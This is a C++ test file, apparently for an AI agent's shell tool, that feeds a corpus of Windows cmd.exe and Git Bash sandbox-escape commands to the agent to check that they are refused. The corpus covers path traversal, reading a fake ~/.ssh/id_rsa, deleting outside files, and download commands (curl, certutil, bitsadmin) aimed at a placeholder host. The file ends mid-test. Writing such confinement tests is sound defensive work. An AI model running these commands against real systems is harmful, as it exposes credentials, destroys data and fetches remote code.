// Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
// SPDX-License-Identifier: MIT

// The Windows side of test_shell_confinement.cpp: each case is its own
// `gaiacpp --mcp --dangerously-skip-permissions` in a throwaway folder, once with
// cmd.exe as the shell and once with Git Bash, and only the guards stand between
// the command and the canary files beside that folder. What is checked is what
// happened: no canary text in any result, nothing outside the folder changed,
// and the case inside its time limit.

#include <gtest/gtest.h>

#ifdef _WIN32

#include <httplib.h>

#include <algorithm>
#include <atomic>
#include <cctype>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <functional>
#include <map>
#include <random>
#include <sstream>
#include <string>
#include <thread>
#include <vector>

#include "../agents/gaiacpp/bash_tools.h"
#include "gaia/process.h"
#include "gaia/shell_guard.h"
#include "gaia/types.h"
#include "gaia/workspace.h"
#include "support/env.h"

using gaia::json;

namespace {

namespace fs = std::filesystem;
using Clock = std::chrono::steady_clock;

const char* const kOutsideCanary = "CANARY-OUTSIDE-7f3a";
const char* const kHomeCanary = "CANARY-HOME-51c2";
const char* const kKeyCanary = "CANARY-KEY-9be0";
const char* const kNetCanary = "CANARY-NET-44d1";
const char* const kOutsideName = "OUTNAME-3c1e";  // a file name: listing the outside folder shows it
const char* const kShared = "SHARED-ORIGINAL";

std::string replaced(std::string text, const std::string& from, const std::string& to) {
    for (size_t at = text.find(from); at != std::string::npos; at = text.find(from, at + to.size())) {
        text.replace(at, from.size(), to);
    }
    return text;
}

// Counts every request: commands reach it as their HTTP proxy.
class CanaryProxy {
public:
    CanaryProxy() {
        server_.set_pre_routing_handler([this](const httplib::Request&, httplib::Response& res) {
            ++hits_;
            res.set_content(kNetCanary, "text/plain");
            return httplib::Server::HandlerResponse::Handled;
        });
        port_ = server_.bind_to_any_port("127.0.0.1");
        if (port_ <= 0) throw std::runtime_error("the canary proxy could not bind to 127.0.0.1");
        thread_ = std::thread([this] { server_.listen_after_bind(); });
    }
    ~CanaryProxy() {
        server_.stop();
        if (thread_.joinable()) thread_.join();
    }
    int port() const { return port_; }
    int hits() const { return hits_.load(); }

private:
    httplib::Server server_;
    std::thread thread_;
    int port_ = 0;
    std::atomic<int> hits_{0};
};

// Everything under `root` but the working folder and the harness's own files: path -> what it is.
std::map<std::string, std::string> snapshot(const fs::path& root) {
    std::map<std::string, std::string> out;
    std::error_code ec;
    for (fs::recursive_directory_iterator it(root, fs::directory_options::skip_permission_denied, ec), end;
         !ec && it != end; it.increment(ec)) {
        const std::string rel = fs::relative(it->path(), root, ec).generic_string();
        if (rel == "ws" || rel == "harness" || rel == "gaia-home") {
            it.disable_recursion_pending();
            continue;
        }
        const fs::file_status st = it->symlink_status(ec);
        if (fs::is_symlink(st)) {
            out[rel] = "link";
        } else if (fs::is_directory(st)) {
            out[rel] = "dir";
        } else {
            std::ifstream in(it->path(), std::ios::binary);
            std::stringstream text;
            text << in.rdbuf();
            out[rel] = "file:" + std::to_string(static_cast<int>(fs::status(it->path(), ec).permissions())) + ":" +
                       text.str();
        }
    }
    return out;
}

enum class Shell { Cmd, GitBash };

struct Case {
    std::string id;
    std::vector<std::string> steps;
    std::string expect = "any";  // any | refused | allowed
    bool noWeb = false;
    std::string stdoutHas;       // allowed cases: what the last step prints
};

std::string forwardSlashes(std::string p) {
    std::replace(p.begin(), p.end(), '\\', '/');
    return p;
}

// C:\x\y -> /c/x/y, as Git Bash spells it.
std::string msysPath(const std::string& windows) {
    std::string p = forwardSlashes(windows);
    if (p.size() >= 2 && p[1] == ':') {
        p = "/" + std::string(1, static_cast<char>(std::tolower(static_cast<unsigned char>(p[0])))) + p.substr(2);
    }
    return p;
}

// C:\x\y -> \\127.0.0.1\C$\x\y: the same file through the administrative share.
std::string uncPath(const std::string& windows) {
    if (windows.size() < 3 || windows[1] != ':') return windows;
    return std::string("\\\\127.0.0.1\\") + static_cast<char>(std::toupper(static_cast<unsigned char>(windows[0]))) +
           "$" + windows.substr(2);
}

// The Git for Windows root (holding bin\bash.exe) the shell detection found, or "".
fs::path gitRoot() {
    std::string shell = gaia::BashTools::detectShell();
    shell.erase(std::remove(shell.begin(), shell.end(), '"'), shell.end());
    if (shell.empty()) return {};
    fs::path p(shell);
    p = p.parent_path();  // bin or usr\bin
    if (p.filename() == "bin" && p.parent_path().filename() == "usr") p = p.parent_path();
    return p.parent_path();
}

std::string systemPath() {
    const std::string windows = gaia::getEnvVar("SystemRoot", "C:\\Windows");
    return windows + "\\System32;" + windows + ";" + windows + "\\System32\\WindowsPowerShell\\v1.0";
}

class WindowsCorpus {
public:
    WindowsCorpus(fs::path base, int proxyPort) : base_(std::move(base)), proxyPort_(proxyPort) {}

    // Failures of one case, empty when it was contained.
    std::vector<std::string> run(const Case& c, Shell shell, size_t index) {
        std::vector<std::string> failures;
        const auto fail = [&failures](const std::string& why) { failures.push_back(why); };
        const fs::path root = base_ / ((shell == Shell::Cmd ? "cmd-" : "bash-") + std::to_string(index));
        const fs::path ws = root / "ws", outside = root / "outside", home = root / "home", harness = root / "harness";
        fs::create_directories(ws / "sub");
        fs::create_directories(outside / "dir");
        fs::create_directories(home / ".ssh");
        fs::create_directories(harness);
        std::ofstream(outside / "secret.txt") << kOutsideCanary << "\n";
        std::ofstream(outside / "note.txt") << kOutsideCanary << "\n";
        std::ofstream(outside / "shared.txt") << kShared << "\n";
        std::ofstream(outside / (std::string(kOutsideName) + ".txt")) << "name only\n";
        std::ofstream(home / "homefile.txt") << kHomeCanary << "\n";
        std::ofstream(home / ".ssh" / "id_rsa") << kKeyCanary << "\n";
        std::ofstream(ws / "in.txt") << "inside text\n";
        std::ofstream(ws / "sub" / "a.txt") << "sub a\n";
        std::error_code linkEc;
        fs::create_directory_symlink(outside, ws / "link_out", linkEc);
        fs::create_hard_link(outside / "shared.txt", ws / "hard.txt", linkEc);

        const std::string out = outside.string();
        const std::string drive = outside.root_name().string();
        const char otherDrive = std::toupper(static_cast<unsigned char>(drive[0])) == 'C' ? 'D' : 'C';
        const std::map<std::string, std::string> words = {
            {"@@OUTR@@", out.substr(drive.size())},
            {"@@OUTRF@@", forwardSlashes(out.substr(drive.size()))},
            {"@@DRIVE@@", drive},
            {"@@OTHERDRIVE@@", std::string(1, otherDrive) + ":"},
            {"@@OUTW@@", out},
            {"@@OUTF@@", forwardSlashes(out)},
            {"@@OUTP@@", msysPath(out)},
            {"@@OUTUNC@@", uncPath(out)},
            {"@@HOMEW@@", home.string()},
            {"@@WS@@", ws.string()}};
        const auto filled = [&words](std::string text) {
            for (const auto& [from, to] : words) text = replaced(std::move(text), from, to);
            return text;
        };

        const fs::path requestsFile = harness / "requests.jsonl";
        {
            std::ofstream requests(requestsFile, std::ios::binary);
            requests << json{{"jsonrpc", "2.0"}, {"id", 0}, {"method", "initialize"},
                             {"params", {{"protocolVersion", "2024-11-05"}, {"capabilities", json::object()},
                                         {"clientInfo", {{"name", "corpus"}, {"version", "0"}}}}}}
                            .dump()
                     << "\n";
            int n = 0;
            for (const auto& step : c.steps) {
                const json call = {{"name", "bash_execute"},
                                   {"arguments", {{"command", filled(step)}, {"timeout_ms", 8000}}}};
                requests << json{{"jsonrpc", "2.0"}, {"id", ++n}, {"method", "tools/call"}, {"params", call}}.dump()
                         << "\n";
            }
        }

        // cmd.exe: nothing on PATH that looks like a POSIX shell. Git Bash: its bin folders first.
        std::string path = systemPath();
        if (shell == Shell::GitBash) {
            const fs::path git = gitRoot();
            path = (git / "bin").string() + ";" + (git / "usr" / "bin").string() + ";" + path;
        }
        const std::string proxy = "http://127.0.0.1:" + std::to_string(proxyPort_);
        const std::map<std::string, std::string> env = {
            {"PATH", path},
            {"HOME", home.string()},
            {"USERPROFILE", home.string()},
            {"GAIA_HOME", (root / "gaia-home").string()},
            {"GAIACPP_CONFIG", (harness / "no-config.json").string()},
            {"http_proxy", proxy}, {"https_proxy", proxy}, {"HTTP_PROXY", proxy}, {"HTTPS_PROXY", proxy},
            {"ALL_PROXY", proxy}, {"NO_PROXY", ""}, {"no_proxy", ""},
            {"GIT_TERMINAL_PROMPT", "0"},
            {"CORPUS_OUTSIDE", out},
            {"GAIA_CONFIG_FILE", ""}, {"GAIA_CONFIG_DIR", ""}, {"LEMONADE_BASE_URL", ""}, {"GAIA_BASE_URL", ""}};
        std::string bin = GAIACPP_BIN;
        if (bin.find(' ') != std::string::npos) bin = "\"" + bin + "\"";
        const std::string command = bin +
                                    " --mcp --base-url http://127.0.0.1:9/api/v1 --dangerously-skip-permissions"
                                    " --no-memory --no-skills" +
                                    (c.noWeb ? " --no-web" : "") + " < \"" + requestsFile.string() + "\"";

        const auto before = snapshot(root);
        const int hitsBefore = proxyHits_ ? proxyHits_() : 0;
        const auto started = Clock::now();
        const gaia::ProcessResult r = gaia::ProcessRunner::run(command, 30000, ws.string(), env, 1 << 20);
        const double seconds = std::chrono::duration<double>(Clock::now() - started).count();
        if (r.timedOut) fail("did not finish in 30 s");
        else if (seconds > 20.0) fail("took " + std::to_string(seconds) + " s");

        const std::string output = r.stdout_output;
        for (const char* canary : {kOutsideCanary, kHomeCanary, kKeyCanary, kNetCanary, kOutsideName}) {
            if (output.find(canary) != std::string::npos) fail(std::string("a result holds ") + canary);
        }
        if (proxyHits_ && proxyHits_() != hitsBefore) fail("a request reached the canary proxy");
        const auto after = snapshot(root);
        if (after != before) {
            std::string diff;
            for (const auto& [p, what] : after) {
                const auto was = before.find(p);
                if (was == before.end()) diff += " +" + p;
                else if (was->second != what) diff += " ~" + p;
            }
            for (const auto& [p, what] : before) {
                if (!after.count(p)) diff += " -" + p;
            }
            fail("changed outside the working folder:" + diff);
        }

        std::map<int, json> results;
        std::istringstream lines(output);
        for (std::string line; std::getline(lines, line);) {
            const json message = json::parse(line, nullptr, false);
            if (!message.is_object() || !message.contains("id") || !message["id"].is_number_integer()) continue;
            const json& result = message.contains("result") ? message["result"] : message["error"];
            json body = result;
            if (result.is_object() && result.contains("content") && result["content"].is_array() &&
                !result["content"].empty()) {
                const std::string text = result["content"][0].value("text", "");
                body = json::parse(text, nullptr, false);
                if (body.is_discarded()) body = json{{"text", text}};
                if (result.value("isError", false) && body.is_object() && !body.contains("error")) body["error"] = text;
            }
            results[message["id"].get<int>()] = body;
        }
        for (size_t step = 1; step <= c.steps.size(); ++step) {
            const std::string label = "step " + std::to_string(step) + " (" + c.expect + "): ";
            if (!results.count(static_cast<int>(step))) {
                fail(label + "no reply. stderr: " + r.stderr_output.substr(0, 300));
                continue;
            }
            const json& res = results[static_cast<int>(step)];
            const std::string text = res.dump(-1, ' ', false, json::error_handler_t::replace);
            const bool refused = res.is_object() && res.contains("error") && !res.contains("exit_code");
            if (c.expect == "refused" && !refused) {
                fail(label + "it ran, exit code " + std::to_string(res.is_object() ? res.value("exit_code", -1) : -1));
            }
            if (c.expect == "allowed" && (refused || (res.is_object() && res.value("exit_code", 0) != 0))) {
                fail(label + "an ordinary command did not run: " + text.substr(0, 300));
            }
            if (step == c.steps.size() && !c.stdoutHas.empty() &&
                (!res.is_object() || res.value("stdout", "").find(c.stdoutHas) == std::string::npos)) {
                fail(label + "stdout lacks '" + c.stdoutHas + "': " + text.substr(0, 300));
            }
        }
        std::error_code ec;
        if (failures.empty()) fs::remove_all(root, ec);
        return failures;
    }

    std::function<int()> proxyHits_;

private:
    fs::path base_;
    int proxyPort_;
};

fs::path freshBase(const std::string& name) {
    std::mt19937_64 rng(std::random_device{}());
    const fs::path base = fs::temp_directory_path() / (name + "-" + std::to_string(rng()));
    fs::create_directories(base);
    return base;
}

void runCorpus(const std::vector<Case>& cases, Shell shell) {
    CanaryProxy proxy;
    const fs::path base = freshBase(shell == Shell::Cmd ? "gaia-wincorpus-cmd" : "gaia-wincorpus-bash");
    WindowsCorpus corpus(base, proxy.port());
    corpus.proxyHits_ = [&proxy] { return proxy.hits(); };
    size_t index = 0;
    for (const auto& c : cases) {
        const auto failures = corpus.run(c, shell, index++);
        for (const auto& f : failures) ADD_FAILURE() << c.id << ": " << f;
    }
    std::error_code ec;
    if (!::testing::Test::HasFailure()) fs::remove_all(base, ec);
}

// cmd.exe's own ways out of the folder: drive-relative paths, %VAR% and substrings of them,
// carets, cd /d, pushd, for /f, copy-and-read, the administrative share, \\?\ and links.
std::vector<Case> cmdCases() {
    return {
        {"control-type", {"type in.txt"}, "allowed", false, "inside text"},
        {"control-dir", {"dir /b sub"}, "allowed", false, "a.txt"},
        {"control-type-sub", {"type sub\\a.txt"}, "allowed", false, "sub a"},
        {"control-dir-sub", {"dir sub"}, "allowed", false, "a.txt"},
        {"rel-dotdot", {"type ..\\outside\\secret.txt"}},
        {"rel-forward-slash", {"type ../outside/secret.txt"}},
        {"rel-quoted", {"type \"..\\outside\\secret.txt\""}},
        {"rel-through-sub", {"type sub\\..\\..\\outside\\secret.txt"}},
        {"rel-redirect-in", {"more < ..\\outside\\secret.txt"}},
        {"drive-relative", {"type C:..\\outside\\secret.txt"}},
        {"drive-root", {"type @@OUTR@@\\note.txt"}, "refused"},
        {"drive-root-quoted", {"type \"@@OUTR@@\\note.txt\""}, "refused"},
        {"drive-root-forward", {"type @@OUTRF@@/note.txt"}, "refused"},
        {"drive-root-after-comma", {"type in.txt,@@OUTR@@\\note.txt"}, "refused"},
        {"drive-root-list", {"dir /b @@OUTR@@"}, "refused"},
        {"drive-root-bare", {"dir /b \\"}, "refused"},
        {"drive-root-cd", {"cd \\ && dir /b"}, "refused"},
        {"drive-root-write", {"echo x>@@OUTR@@\\w8.txt"}, "refused"},
        {"drive-relative-up", {"type @@DRIVE@@..\\outside\\note.txt"}, "refused"},
        {"drive-relative-list", {"dir /b @@DRIVE@@.."}, "refused"},
        {"drive-relative-other-drive", {"type @@OTHERDRIVE@@note.txt"}, "refused"},
        {"var-path", {"type %CORPUS_OUTSIDE%\\note.txt"}, "refused"},
        {"var-path-quoted", {"type \"%CORPUS_OUTSIDE%\\note.txt\""}, "refused"},
        {"long-prefix-list", {"dir /b \\\\?\\@@OUTW@@"}, "refused"},
        {"abs-path", {"type @@OUTW@@\\secret.txt"}},
        {"abs-forward-slashes", {"type @@OUTF@@/secret.txt"}},
        {"abs-unc-admin-share", {"type @@OUTUNC@@\\secret.txt"}},
        {"abs-long-prefix", {"type \\\\?\\@@OUTW@@\\secret.txt"}},
        {"home-var", {"type %USERPROFILE%\\homefile.txt"}},
        {"home-key", {"type %USERPROFILE%\\.ssh\\id_rsa"}},
        {"home-homedrive", {"type %HOMEDRIVE%%HOMEPATH%\\homefile.txt"}},
        {"cd-var", {"type %CD%\\..\\outside\\secret.txt"}},
        {"cd-var-substring", {"type %CD:~0,-2%outside\\secret.txt"}},
        {"caret-in-program", {"ty^pe ..\\outside\\secret.txt"}},
        {"caret-in-path", {"type ..^\\outside^\\secret.txt"}},
        {"cd-up-and", {"cd .. && type outside\\secret.txt"}},
        {"cd-up-amp", {"cd .. & type outside\\secret.txt"}},
        {"cd-d-absolute", {"cd /d @@OUTW@@ && type secret.txt"}},
        {"cd-persists", {"cd ..", "type outside\\secret.txt"}},
        {"pushd-up", {"pushd .. && type outside\\secret.txt"}},
        {"set-var-later-call", {"set P=..\\outside", "type %P%\\secret.txt"}},
        {"for-f-reads", {"for /f \"delims=\" %a in (..\\outside\\secret.txt) do @echo %a"}},
        {"for-glob", {"for %f in (..\\outside\\*) do @type %f"}},
        {"findstr-outside", {"findstr CANARY ..\\outside\\*"}},
        {"findstr-recursive-parent", {"findstr /s CANARY ..\\*"}},
        {"dir-parent-recursive", {"dir /s /b .."}},
        {"dir-outside", {"dir /b ..\\outside"}},
        {"where-recursive", {"where /r .. *.txt"}},
        {"cmd-c", {"cmd /c type ..\\outside\\secret.txt"}},
        {"cmd-c-quoted", {"cmd /c \"type ..\\outside\\secret.txt\""}},
        {"powershell-get-content", {"powershell -NoProfile -Command \"Get-Content ..\\outside\\secret.txt\""}},
        {"copy-then-read", {"copy ..\\outside\\secret.txt c1.txt & type c1.txt"}},
        {"xcopy-then-read", {"xcopy ..\\outside\\secret.txt x\\ /Y /Q & type x\\secret.txt"}},
        {"link-named", {"type link_out\\secret.txt"}},
        {"junction-made-then-read", {"mklink /J j1 ..\\outside & type j1\\secret.txt"}},
        {"write-redirect", {"echo x> ..\\outside\\w1.txt"}},
        {"write-append-canary", {"echo x>> ..\\outside\\secret.txt"}},
        {"write-home", {"echo x> %USERPROFILE%\\w2.txt"}},
        {"write-unc", {"echo x> @@OUTUNC@@\\w3.txt"}},
        {"write-copy-out", {"copy in.txt ..\\outside\\w4.txt"}},
        {"write-move-out", {"copy in.txt m.txt & move m.txt ..\\outside\\"}},
        {"write-del", {"del ..\\outside\\secret.txt"}},
        {"write-rd", {"rd /s /q ..\\outside"}},
        {"write-mkdir", {"mkdir ..\\outside\\w5"}},
        {"write-ren", {"ren ..\\outside\\secret.txt s2.txt"}},
        {"write-attrib", {"attrib +r ..\\outside\\secret.txt"}},
        {"write-cd-then", {"cd .. & echo x> outside\\w6.txt"}},
        {"write-hard-link", {"echo x>> hard.txt"}},
        {"write-through-link", {"echo x> link_out\\w7.txt"}},
        {"net-curl", {"curl -s -m 5 http://canary.invalid/cmd-curl"}, "refused", true},
        {"net-curl-exe", {"curl.exe -s -m 5 http://canary.invalid/cmd-curl-exe"}, "refused", true},
        {"net-powershell", {"powershell -NoProfile -Command \"Invoke-WebRequest http://canary.invalid/ps\""},
         "refused", true},
        {"net-certutil", {"certutil -urlcache -f http://canary.invalid/cu cu.txt"}, "refused", true},
        {"net-bitsadmin", {"bitsadmin /transfer j http://canary.invalid/bits %CD%\\b.txt"}, "refused", true},
        {"hang-ping", {"ping -n 60 127.0.0.1"}},
    };
}

// Git Bash on Windows: the POSIX escapes, plus the Windows spellings of the same places.
std::vector<Case> gitBashCases() {
    return {
        {"control-cat", {"cat in.txt"}, "allowed", false, "inside text"},
        {"control-ls", {"ls sub"}, "allowed", false, "a.txt"},
        {"rel-dotdot", {"cat ../outside/secret.txt"}},
        {"rel-backslashes-quoted", {"cat '..\\outside\\secret.txt'"}},
        {"abs-msys", {"cat @@OUTP@@/secret.txt"}},
        {"abs-drive-forward", {"cat @@OUTF@@/secret.txt"}},
        {"abs-drive-backslash-quoted", {"cat '@@OUTW@@\\secret.txt'"}},
        {"abs-unc-forward", {"cat '@@OUTUNC@@\\secret.txt'"}},
        {"abs-cygdrive", {"cat /cygdrive@@OUTP@@/secret.txt"}},
        {"home-var", {"cat $HOME/homefile.txt"}},
        {"home-tilde-key", {"cat ~/.ssh/id_rsa"}},
        {"userprofile-var", {"cat \"$USERPROFILE/homefile.txt\""}},
        {"cd-up-and", {"cd .. && cat outside/secret.txt"}},
        {"cd-persists", {"cd ..", "cat outside/secret.txt"}},
        {"cd-msys-absolute", {"cd @@OUTP@@ && cat secret.txt"}},
        {"exported-var-later-call", {"export P=../outside", "cat $P/secret.txt"}},
        {"substitution", {"echo $(cat ../outside/secret.txt)"}},
        {"glob-parent", {"cat ../*/secret.txt"}},
        {"glob-lists-outside", {"echo ../outside/*"}},
        {"cmd-double-slash-c", {"cmd //c type ..\\\\outside\\\\secret.txt"}},
        {"cmd-exe-c", {"cmd.exe /c \"type ..\\outside\\secret.txt\""}},
        {"powershell", {"powershell -NoProfile -Command 'Get-Content ../outside/secret.txt'"}},
        {"sh-c", {"sh -c 'cat ../outside/secret.txt'"}},
        {"link-named", {"cat link_out/secret.txt"}},
        {"write-redirect", {"echo x > ../outside/w1.txt"}},
        {"write-msys", {"echo x > @@OUTP@@/w2.txt"}},
        {"write-cp-drive", {"cp in.txt @@OUTF@@/w3.txt"}},
        {"write-rm", {"rm ../outside/secret.txt"}},
        {"write-hard-link", {"echo x >> hard.txt"}},
        {"write-home", {"touch ~/w4.txt"}},
        {"net-curl", {"curl -s -m 5 http://canary.invalid/bash-curl"}, "refused", true},
        {"net-git-clone", {"git clone http://canary.invalid/r.git"}, "refused", true},
        {"hang-sleep", {"sleep 60"}},
    };
}

}  // namespace

TEST(ShellConfinementWindows, EveryCmdEscapeIsStopped) { runCorpus(cmdCases(), Shell::Cmd); }

TEST(ShellConfinementWindows, EveryGitBashEscapeIsStopped) {
    if (gitRoot().empty()) GTEST_SKIP() << "Git for Windows is not installed here";
    runCorpus(gitBashCases(), Shell::GitBash);
}

// A Windows virtual environment keeps its interpreter in Scripts, not bin. The
// folder is matched without regard to case, as Windows does.
TEST(ShellConfinementWindows, AVenvScriptsFolderIsMatchedWithoutRegardToCase) {
    EXPECT_TRUE(gaia::isVenvScriptsFolder("Scripts"));
    EXPECT_TRUE(gaia::isVenvScriptsFolder("scripts"));
    EXPECT_TRUE(gaia::isVenvScriptsFolder("SCRIPTS"));
    EXPECT_TRUE(gaia::isVenvScriptsFolder("bin"));
    EXPECT_FALSE(gaia::isVenvScriptsFolder("Script"));
    EXPECT_FALSE(gaia::isVenvScriptsFolder("Scripts2"));
    EXPECT_FALSE(gaia::isVenvScriptsFolder(""));
}

// Asking about a Windows venv's python names the environment, not the interpreter
// inside it, and opening the environment lets the interpreter run. The Linux half
// of this check is AVenvsPythonRunsWithoutOpeningTheInterpreterOutside.
TEST(ShellConfinementWindows, AVenvsScriptsPythonIsAskedAboutAsItsEnvironment) {
    const fs::path base = freshBase("gaia-win-venv");
    const fs::path ws = base / "ws";
    const fs::path venv = base / "outside" / "venv";
    const fs::path plain = base / "outside" / "plain";
    fs::create_directories(ws);
    fs::create_directories(venv / "Scripts");
    std::ofstream(venv / "pyvenv.cfg") << "home = C:\\Python312\n";
    std::ofstream(venv / "Scripts" / "python.exe") << "MZ";
    std::ofstream(venv / "Scripts" / "python3.exe") << "MZ";
    // A Scripts folder with no pyvenv.cfg beside it is not an environment.
    fs::create_directories(plain / "Scripts");
    std::ofstream(plain / "Scripts" / "python.exe") << "MZ";

    gaia::Workspace workspace({ws.u8string()});
    const std::string cwd = ws.u8string();
    const std::string root = fs::canonical(venv).u8string();
    const auto judge = [&](const std::string& command) {
        return gaia::judgeShellCommand(command, cwd, {}, &workspace);
    };
    const auto run = [&](const fs::path& program) {
        return judge(forwardSlashes(program.u8string()) + " -m pytest -q");
    };

    for (const char* exe : {"python.exe", "python3.exe"}) {
        const auto j = run(venv / "Scripts" / exe);
        EXPECT_FALSE(j.outsideWord.empty()) << exe;
        EXPECT_EQ(fs::path(j.outsidePath).lexically_normal(), fs::path(root).lexically_normal()) << exe;
        EXPECT_FALSE(j.opaque.empty()) << exe << " is still a program file GAIA cannot inspect";
    }
    // Windows finds the folder however the command spells its case.
    const auto lower = run(venv / "scripts" / "python.exe");
    EXPECT_EQ(fs::path(lower.outsidePath).lexically_normal(), fs::path(root).lexically_normal());

    // Without pyvenv.cfg the place is the interpreter itself, not its parent folder.
    const auto notVenv = run(plain / "Scripts" / "python.exe");
    EXPECT_FALSE(notVenv.outsideWord.empty());
    EXPECT_EQ(fs::path(notVenv.outsidePath).filename().u8string(), "python.exe") << notVenv.outsidePath;

    // Opening the environment is enough for its interpreter to run.
    workspace.addRoot(root);
    const auto opened = run(venv / "Scripts" / "python.exe");
    EXPECT_TRUE(opened.outsideWord.empty()) << opened.outsideWord;
    EXPECT_FALSE(opened.opaque.empty()) << "it is still a program file GAIA cannot inspect";

    std::error_code ec;
    fs::remove_all(base, ec);
}

// A system program called by its full path is still refused, but the refusal names the checked
// form: run it by its bare name (#9998, the Windows half of RefusalsNameTheCheckedFormOfAProgram).
TEST(ShellConfinementWindows, AFullPathTarNamesTheBareNameAsTheAlternative) {
    const fs::path base = freshBase("gaia-win-tarpath");
    const fs::path ws = base / "ws";
    fs::create_directories(ws);
    fs::create_directories(base / "outside" / "bin");
    std::ofstream(ws / "a.zip") << "zip";
    std::ofstream(base / "outside" / "bin" / "tar.exe") << "MZ";
    gaia::Workspace workspace({ws.u8string()});
    const std::string tar = forwardSlashes((base / "outside" / "bin" / "tar.exe").u8string());
    const gaia::ShellJudgement j = gaia::judgeShellCommand(tar + " -tf a.zip", ws.u8string(), {}, &workspace);
    EXPECT_EQ(j.outsideWord, tar);
    EXPECT_FALSE(j.opaque.empty()) << "a program file GAIA cannot inspect is still not run unattended";
    const std::string refusal = workspace.outsideRefusal(j.outsideWord, j.outsideWhy);
    EXPECT_NE(refusal.find("Run `tar` by name"), std::string::npos) << refusal;
    std::error_code ec;
    fs::remove_all(base, ec);
}

// In Git Bash /n is drive N:. Division in inline code names no drive; a quoted drive, a drive
// after } and a longer path after ) still do (#11295).
TEST(ShellConfinementWindows, DivisionInInlineCodeIsNotADrive) {
    const fs::path base = freshBase("gaia-win-division");
    const fs::path ws = base / "ws";
    fs::create_directories(ws);
    fs::create_directories(base / "outside");
    gaia::Workspace workspace({ws.u8string()});
    const auto judge = [&](const std::string& command) {
        return gaia::judgeShellCommand(command, ws.u8string(), {}, &workspace);
    };
    for (const char* divides : {"python -c \"d=b'abc'; n=len(d); print((sum(1 for b in d if 32<=b<127)/n))\"",
                                "python -c \"xs=[4]; n=2; print(xs[0]/n)\"", "node -e \"const n=2; console.log((4)/n)\""}) {
        EXPECT_TRUE(judge(divides).outsideWord.empty()) << divides << ": " << judge(divides).outsideWord;
    }
    // The outside folder as Git Bash spells it: /c/Users/... for C:\Users\...
    const std::string real = forwardSlashes(fs::canonical(base / "outside").u8string());
    const std::string out = "/" + std::string(1, static_cast<char>(std::tolower(static_cast<unsigned char>(real[0])))) +
                            real.substr(2);
    for (const std::string& names : {std::string("python -c \"print(open('/n').read())\""),
                                     std::string("python -c \"f(1); open('/n')\""),
                                     std::string("python -c \"x=1 ;print(open( '/n'))\""),
                                     std::string("python -c \"d='x'; print(open(f'{d}/n').read())\""),
                                     std::string("node -e 'const d=\"x\"; require(\"fs\").readdirSync(`${d}/n`)'"),
                                     "python -c \"print(open(str(p)" + out + "))\"",
                                     "python -c \"print(xs[0]" + out + ")\""}) {
        EXPECT_FALSE(judge(names).outsideWord.empty()) << names;
    }
    std::error_code ec;
    fs::remove_all(base, ec);
}

// Slashes that divide, close a tag or belong to a web address name no folder, in a script piped to
// an interpreter as in one given inline; both the word scan and the shell's own reading must agree.
TEST(ShellConfinementWindows, SlashesInPipedCodeAreNotFolders) {
    const fs::path base = freshBase("gaia-win-piped-code");
    const fs::path ws = base / "ws";
    fs::create_directories(ws);
    fs::create_directories(base / "outside");
    gaia::Workspace workspace({ws.u8string()});
    const auto piped = [](const std::string& code) { return "python - <<'EOF'\n" + code + "\nEOF"; };
    const auto refusal = [&](const std::string& command) {
        const auto judged = gaia::judgeShellCommand(command, ws.u8string(), {}, &workspace);
        return judged.outsideWord + workspace.judgeCommand(command, true, ws.u8string()).refusal;
    };
    for (const char* harmless : {
             "k = 9\nfor i in range((k % 4) // 2, 8):\n    print(i // 2)",
             "b = b'abc'\nprint(b.count(b'a') > len(b)//4)",
             "x = '<c:valAx></c:valAx>'\nprint(x.find('</c:valAx>') + 5, '</b>')",
             "import re\nprint(re.sub(r'(?is)<(script|style)[^>]*>.*?</\\1>', '', 'a'))",
             "ns = '{http://schemas.openxmlformats.org/drawingml/2006/main}'\nprint(ns + 'tblPr')",
             "print('.//{http://schemas.openxmlformats.org/drawingml/2006/main}tc')",
             "print('see https://example.com/a/b')",
         }) {
        EXPECT_EQ(refusal(piped(harmless)), "") << harmless;
    }
    const std::string real = forwardSlashes(fs::canonical(base / "outside").u8string());
    const std::string out = "/" + std::string(1, static_cast<char>(std::tolower(static_cast<unsigned char>(real[0])))) +
                            real.substr(2);
    for (const std::string& reaches : {"print(open('" + real + "/a').read())", "print(open('" + out + "/a').read())",
                                       std::string("print(open('//server/share/a').read())"),
                                       std::string("import os\nos.system('ls //server/share')"),
                                       std::string("import os\nos.listdir('//')"),
                                       std::string("import os\nos.system('ls -R // x')"),
                                       std::string("import os\nos.system('cp -r // out')"),
                                       std::string("import os\nos.system('''\nls -R // x\n''')"),
                                       std::string("import urllib.request as u\nu.urlopen('file://server/share/a')"),
                                       "import os\nos.system('cat <" + out + "/a')"}) {
        EXPECT_NE(refusal(piped(reaches)), "") << reaches;
    }
    std::error_code ec;
    fs::remove_all(base, ec);
}

// certutil -hashfile stays refused, and the hint names sha256sum as a Git Bash command, true
// whether the shell is Git Bash or cmd.exe (#9998 review). The guard text is platform
// independent; this pins it under the Windows judge paths.
TEST(ShellConfinementWindows, CertutilHashNamesSha256sumInGitBash) {
    const fs::path base = freshBase("gaia-win-certutil");
    const fs::path ws = base / "ws";
    fs::create_directories(ws);
    fs::create_directories(base / "outside" / "bin");
    std::ofstream(ws / "in.txt") << "x";
    std::ofstream(base / "outside" / "bin" / "certutil.exe") << "MZ";
    gaia::Workspace workspace({ws.u8string()});
    const auto judge = [&](const std::string& command) {
        return gaia::judgeShellCommand(command, ws.u8string(), {}, &workspace);
    };
    const gaia::ShellJudgement bare = judge("certutil -hashfile in.txt SHA256");
    EXPECT_FALSE(bare.opaque.empty()) << "certutil itself stays refused unattended";
    EXPECT_NE(bare.opaque.find("sha256sum (in Git Bash)"), std::string::npos) << bare.opaque;
    const std::string certutil = forwardSlashes((base / "outside" / "bin" / "certutil.exe").u8string());
    const gaia::ShellJudgement byPath = judge(certutil + " -hashfile in.txt SHA256");
    EXPECT_EQ(byPath.outsideWord, certutil);
    const std::string refusal = workspace.outsideRefusal(byPath.outsideWord, byPath.outsideWhy);
    EXPECT_NE(refusal.find("sha256sum (in Git Bash)"), std::string::npos) << refusal;
    EXPECT_NE(byPath.opaque.find("sha256sum (in Git Bash)"), std::string::npos) << byPath.opaque;
    std::error_code ec;
    fs::remove_all(base, ec);
}

// PATH holds folders separated by ';' on Windows, and a program there has an extension.
TEST(ShellConfinementWindows, ProgramsAreLookedUpInEachFolderOnPath) {
    const fs::path base = freshBase("gaia-win-path");
    const fs::path ws = base / "ws";
    const fs::path before = base / "before";
